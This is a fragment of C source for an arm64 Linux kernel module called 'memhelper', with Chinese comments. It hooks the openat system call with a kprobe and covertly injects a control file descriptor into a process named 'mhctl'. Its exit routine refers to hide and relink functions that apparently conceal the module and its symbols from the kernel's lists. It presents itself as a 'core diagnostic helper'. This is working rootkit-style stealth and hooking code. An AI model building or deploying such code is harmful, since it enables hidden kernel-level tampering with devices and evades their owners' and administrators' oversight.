 * mhctl 侧不用改：它本来就是用 /proc/self/fd/N readlink 找 anon tag。
 */
static struct file *g_hot_file;
static atomic_t g_hot_guard = ATOMIC_INIT(0);
static pid_t g_hot_pid;
static unsigned long g_hot_hits;
static bool g_hot_armed;
static struct kprobe g_hot_kp;
static bool g_hot_kp_ok;

static int mh_hot_prepare(void)
{
	struct mh_priv *priv;
	struct file *file;

	if (g_hot_file)
		return 0;
	priv = kzalloc(sizeof(*priv), GFP_KERNEL);
	if (!priv)
		return -ENOMEM;
	priv->magic = MH_MAGIC;
	priv->probe_fd = -1;

	file = anon_inode_getfile(MH_ANON_TAG, &mh_fops, priv, O_RDWR);
	if (IS_ERR(file)) {
		int err = PTR_ERR(file);

		kfree(priv);
		return err;
	}
	g_hot_file = file;               /* 长期持有这一个引用，永不 fput */
	pr_info("%s: hot file prepared (%px)\n", TAG, file);
	return 0;
}

static int mh_hot_kp_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct file *f = g_hot_file;
	int fd;

	if (!f)
		return 0;
	/* 先做最便宜的过滤：绝大多数进程 comm 首字母都不是 'm' */
	if (!current->comm[0] || current->comm[0] != 'm')
		return 0;
	/* 不用 strncmp：它可能落到未导出符号上，手写前缀比较最保险 */
	{
		const char *want = "mhctl";
		int i;

		for (i = 0; i < 5; i++)
			if (current->comm[i] != want[i])
				return 0;
	}
	/* 注意：不能用 atomic_try_cmpxchg(&v, 0, 1) —— 它的第二个参数是 int*，传 0 就是
	 * NULL 解引用，实测在 kprobe 里触发 BRK f2000001 直接整机重启（ramoops 已留）。
	 * 用返回旧值的 atomic_cmpxchg 才安全。 */
	if (atomic_cmpxchg(&g_hot_guard, 0, 1) != 0)
		return 0;
	if (g_hot_pid == current->pid) {          /* 同一进程只投一次 */
		atomic_set(&g_hot_guard, 0);
		return 0;
	}
	fd = get_unused_fd_flags(O_CLOEXEC);
	if (fd < 0) {
		atomic_set(&g_hot_guard, 0);
		return 0;
	}
	get_file(f);
	fd_install(fd, f);
	g_hot_pid = current->pid;
	g_hot_hits++;
	pr_info("%s: hot inject fd=%d into %s[%d] (hits=%lu)\n",
		TAG, fd, current->comm, current->pid, g_hot_hits);
	atomic_set(&g_hot_guard, 0);
	return 0;
}

static int mh_hot_arm(void)
{
	int ret;

	if (g_hot_armed && g_hot_kp_ok)
		return 0;
	g_hot_kp = (struct kprobe){ .symbol_name = "__arm64_sys_openat" };
	g_hot_kp.pre_handler = mh_hot_kp_pre;
	ret = register_kprobe(&g_hot_kp);
	if (ret) {
		pr_err("%s: hot kprobe on __arm64_sys_openat -> %d\n", TAG, ret);
		g_hot_kp_ok = false;
		return ret;
	}
	g_hot_kp_ok = true;
	g_hot_armed = true;
	pr_info("%s: hot inject armed on %s\n", TAG, g_hot_kp.symbol_name);
	return 0;
}

static void mh_hot_disarm(void)
{
	if (g_hot_kp_ok) {
		unregister_kprobe(&g_hot_kp);
		g_hot_kp_ok = false;
	}
	g_hot_armed = false;
}

static void mh_hot_release(void)
{
	mh_hot_disarm();
	if (g_hot_file) {
		fput(g_hot_file);
		g_hot_file = NULL;
	}
}

u64 mh_hot_stat(void)
{
	return ((u64)g_hot_hits << 32) | (u64)(g_hot_pid & 0xffffffff);
}

static int __init mh_init(void)
{
	int fd;

	pr_info("%s: ---- v6 build (multi-page hide + page reclaim + epoll entry) ----\n", TAG);
	pr_info("%s: module name = %s\n", TAG, THIS_MODULE->name);
	pr_info("%s: version = %d.%d.%d this_module=%px\n", TAG,
		(LINUX_VERSION_CODE >> 16) & 0xff,
		(LINUX_VERSION_CODE >> 8) & 0xff,
		LINUX_VERSION_CODE & 0xff, THIS_MODULE);

	if (mh_anchor)
		mh_anchor();

	/* N1 热投递：预建 anon file + 挂 __arm64_sys_openat，失败不阻开机 */
	if (mh_hot_prepare())
		pr_warn("%s: hot file prepare failed\n", TAG);
	else if (mh_hot_arm())
		pr_warn("%s: hot inject kprobe not armed\n", TAG);

	fd = mh_probe_delivery();
	if (fd < 0)
		pr_warn("%s: delivery probe failed (%d)\n", TAG, fd);

	pr_info("%s: init done (no module_param, ioctl on anon fd)\n", TAG);
	return 0;
}

static void __exit mh_exit(void)
{
	/* 规则表自动施加引擎：先停定时器并释放 blob，再拆钩子 */
	mh_auto_exit();
	mh_hot_release();
	/* 必须先拆所有 kprobe/kretprobe，再回链，否则卸载时钩子会指向已释放代码 */
	mh_mod_remove();
	mh_ksym_remove();
	unregister_kretprobe(&kr_ref);
	kr_ref.entry_handler = NULL;
	mh_hide_remove();
	mh_disarm();
	mh_relink_self();
	if (g_priv)
		g_priv = NULL;
	pr_info("%s: exit\n", TAG);
}

module_init(mh_init);
module_exit(mh_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("core diagnostic helper");
MODULE_AUTHOR("memhelper");
